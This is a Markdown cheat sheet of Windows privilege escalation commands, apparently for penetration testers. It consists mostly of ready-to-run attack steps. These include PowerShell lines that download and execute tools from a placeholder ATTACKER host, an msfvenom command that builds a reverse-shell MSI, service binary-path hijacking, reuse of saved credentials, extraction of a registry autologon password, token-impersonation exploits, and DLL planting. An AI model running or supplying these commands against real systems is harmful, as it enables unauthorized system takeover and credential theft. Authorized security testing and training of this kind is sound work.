# Windows Privilege Escalation

## Automated Tools
```powershell
# WinPEAS
iex(new-object net.webclient).downloadstring('http://ATTACKER/winpeas.exe')

# PowerUp
iex(new-object net.webclient).downloadstring('http://ATTACKER/PowerUp.ps1')
Invoke-AllChecks

# Seatbelt
.\Seatbelt.exe -group=all
```

## Manual Enumeration

### System Info
```powershell
systeminfo
hostname
whoami /all
net user
net localgroup administrators
```

### Unquoted Service Paths
```powershell
wmic service get name,displayname,pathname,startmode | findstr /i auto | findstr /i /v "C:\Windows\\"
# If unquoted path with spaces, place binary in writable directory
```

### Weak Service Permissions
```powershell
# Check service permissions
accesschk.exe /accepteula -uwcqv "Everyone" *
sc qc <service_name>

# Modify service binary path
sc config <service> binpath= "C:\path\to\evil.exe"
sc stop <service>
sc start <service>
```

### AlwaysInstallElevated
```powershell
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# If both = 1, create malicious MSI
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER LPORT=PORT -f msi > evil.msi
msiexec /quiet /qn /i evil.msi
```

### Scheduled Tasks
```powershell
schtasks /query /fo LIST /v
# Look for tasks running as SYSTEM with writable binaries
```

### Stored Credentials
```powershell
cmdkey /list
# If stored creds:
runas /savecred /user:Administrator "cmd.exe /c whoami > C:\temp\output.txt"
```

### Registry Autologon
```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
```

### Token Impersonation
```powershell
# If SeImpersonatePrivilege enabled
whoami /priv
# Use: JuicyPotato, PrintSpoofer, GodPotato, SweetPotato
.\PrintSpoofer.exe -c "cmd /c whoami"
```

### DLL Hijacking
```powershell
# Find missing DLLs
procmon.exe  # Filter for "NAME NOT FOUND" on DLLs
# Place malicious DLL in writable PATH directory
```

### Network
```powershell
ipconfig /all
netstat -ano
route print
arp -a
```

## Resources
- LOLBAS: https://lolbas-project.github.io/
- PayloadsAllTheThings: Windows Privilege Escalation
- HackTricks: https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation
